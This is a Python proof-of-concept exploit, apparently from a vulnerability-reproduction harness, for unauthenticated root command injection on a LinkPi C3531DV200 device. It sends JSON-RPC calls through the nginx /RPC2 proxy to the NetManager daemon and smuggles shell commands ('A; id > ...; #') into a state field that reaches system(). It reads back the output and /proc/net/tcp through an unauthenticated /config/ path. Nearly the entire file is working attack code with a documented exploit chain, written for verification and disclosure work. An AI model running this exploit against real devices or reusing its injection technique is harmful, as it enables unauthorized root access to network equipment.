#!/usr/bin/env python3
"""VULN-netmanager-rpc-cmd-injection - LinkPi C3531DV200 20260930 unauthenticated root
command injection through the nginx /RPC2 reverse proxy into the vendor NetManager
JSON-RPC daemon (127.0.0.1:6002).

Chain (nginx front-end :80, no authentication anywhere on /RPC2):
    POST /RPC2  ->  nginx proxy_pass http://127.0.0.1:6002/RPC
                ->  /link/bin/NetManager (vendor Qt JSON-RPC server, libLinkBase)
                    JsonRPCServer dispatches methods onto Worker (object "net"):

    net.update(QString json)       Worker::update()
        Json::decode(json) -> QVariant map -> this->m_state (Worker+0x14)
        (also rewrites /link/config/netManager.json)

    net.onNewEvent(QString type, QVariant)
        Worker::onNewEvent(): for type == "dhcpDone" it calls LinkObject::invoke("getState"),
        and when the state has no gateway it builds

            "echo " + m_state["interface"][ m_state["gw"].toString() ]["ip"].toString()
                   + " > /etc/hostname"

        then executes it with system(); then system("hostname -F /etc/hostname").

    m_state is fully attacker-controlled through net.update(), so the "ip" string reaches
    system() unquoted -> shell command injection as root (NetManager runs as root).

Steps (all through the nginx front-end, docker-published port 80):
  1. control: GET /dashboard.php                 -> 302 /login.php (UI is session gated)
  2. control: GET /config/<probe>.txt            -> 404 (absent before trigger)
  3. trigger A: POST /RPC2  net.update           (attacker-controlled state JSON)
  4. trigger B: POST /RPC2  net.onNewEvent       ["dhcpDone", "x"] -> system() runs the echo line
  5. readback:  GET /config/<probe>.txt          -> uid=0(root) gid=0(root) groups=0(root)
  6. source check: same injection writes /proc/net/tcp into /link/config/<src>.txt;
     the ESTABLISHED :80 connection shows a non-loopback client (Docker port forward).

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import json
import os
import re
import secrets
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def jsonrpc(base, method, params):
    payload = json.dumps({"id": 1, "jsonrpc": "2.0", "method": method, "params": params}).encode("utf-8")
    st, hdrs, body = http_request(base + "/RPC2", method="POST",
                                  headers={"Content-Type": "application/json"}, data=payload)
    obj = None
    try:
        obj = json.loads(body)
    except Exception:
        pass
    return st, body, obj


def decode_proc_addr(addr):
    ip_hex, port_hex = addr.split(":")
    raw = bytes.fromhex(ip_hex)
    return ".".join(str(b) for b in raw[::-1]), int(port_hex, 16)


def parse_established_clients(proc_tcp_text, local_port=80):
    out = []
    for line in proc_tcp_text.splitlines():
        f = line.split()
        if len(f) < 4 or not re.fullmatch(r"\d+:", f[0]):
            continue
        try:
            lip, lport = decode_proc_addr(f[1])
            rip, rport = decode_proc_addr(f[2])
        except Exception:
            continue
        if f[3] == "01" and lport == local_port:
            out.append((lip, lport, rip, rport))
    return out


def make_state(gw_key, ip_value):
    """m_state map expected by Worker::onNewEvent dhcpDone branch:
       state["interface"][ state["gw"].toString() ]["ip"].toString() -> ip string"""
    return {"gw": gw_key, "interface": {gw_key: {"ip": ip_value}}}


def wait_state_gw(base, gw_key, timeout=6.0):
    """net.getState() reflects the state that net.update() queued (async via LinkObject);
    poll until result["gw"] == gw_key, so onNewEvent's getState() sees our state."""
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        st, body, obj = jsonrpc(base, "net.getState", [])
        try:
            last = obj["result"].get("gw")
        except Exception:
            last = None
        if last == gw_key:
            return True, last
        time.sleep(0.1)
    return False, last


def trigger(base, gw_key, ip_value):
    """net.update(state) then net.onNewEvent("dhcpDone", ...) -> Worker::onNewEvent system()."""
    st_u, body_u, obj_u = jsonrpc(base, "net.update", [json.dumps(make_state(gw_key, ip_value))])
    synced, gw_now = wait_state_gw(base, gw_key)
    st_e, body_e, obj_e = jsonrpc(base, "net.onNewEvent", ["dhcpDone", "x"])
    return (st_u, body_u, obj_u), (st_e, body_e, obj_e), synced, gw_now


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    probe = "nm_%s.txt" % secrets.token_hex(4)
    srcprobe = "nm_src_%s.txt" % secrets.token_hex(4)
    # use a gateway/interface key that is not a real device interface: the dhcpDone
    # branch iterates the state's interface map to reconfigure interfaces (ip addr del ...)
    # and crashes the emulated daemon when it hits a real one; a fake key reaches the
    # system("echo ... > /etc/hostname") sink just the same.
    gw_key = "nmk_%s" % secrets.token_hex(3)
    checks = Checks()
    evidence_parts = []

    # 1. control: the web UI page itself is session gated
    st, hdrs, body = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php redirects to login (session gate exists)",
               st in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st, loc))

    # 2. control: readback file absent before the trigger
    st, hdrs, body = http_request(base + "/config/" + probe)
    checks.add("control: GET /config/%s is 404 before trigger" % probe, st == 404, "HTTP %s" % st)

    # 3. trigger: set attacker-controlled state then raise the dhcpDone event
    (st_u, body_u, obj_u), (st_e, body_e, obj_e), synced, gw_now = trigger(
        base, gw_key, "A; id > /link/config/%s; #" % probe)
    ok_update = st_u == 200 and isinstance(obj_u, dict) and obj_u.get("result") is True
    checks.add("trigger: POST /RPC2 net.update accepted unauthenticated", ok_update,
               "HTTP %s body[:120]=%r" % (st_u, body_u[:120]))
    checks.add("trigger: net.getState() shows the attacker state as current gw", synced,
               "gw=%r (expected %r)" % (gw_now, gw_key))
    ok_event = st_e == 200 and isinstance(obj_e, dict) and "error" not in obj_e
    checks.add("trigger: POST /RPC2 net.onNewEvent(dhcpDone) accepted unauthenticated", ok_event,
               "HTTP %s body[:120]=%r" % (st_e, body_e[:120]))

    # 4. readback through the unauthenticated /config/ alias
    st, hdrs, body = http_request(base + "/config/" + probe)
    m = re.search(r"uid=0\(root\)\s+gid=0\(root\)", body)
    checks.add("readback: GET /config/%s shows command output as root" % probe,
               st == 200 and bool(m), "HTTP %s body=%r" % (st, body.strip()[:120]))
    if m:
        evidence_parts.append("GET /config/%s -> %r" % (probe, body.strip()[:80]))

    # 5. source address evidence inside the container: /proc/net/tcp
    (st_u2, _, _), (st_e2, _, _), synced2, gw_now2 = trigger(
        base, gw_key, "A; cat /proc/net/tcp > /link/config/%s; #" % srcprobe)
    st2, hdrs2, proc_tcp = http_request(base + "/config/" + srcprobe)
    conns = parse_established_clients(proc_tcp, 80) if st2 == 200 else []
    non_loop = [c for c in conns if c[2] not in ("127.0.0.1", "0.0.0.0")]
    checks.add("source: request arrives from non-loopback client (container /proc/net/tcp)",
               st_u2 == 200 and st_e2 == 200 and synced2 and st2 == 200 and bool(non_loop),
               "HTTP %s/%s established on :80 -> %r" % (st_u2, st2, conns[:4]))
    if non_loop:
        evidence_parts.append("container-side source %s" % non_loop[0][2])

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "root command execution via /RPC2 NetManager")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
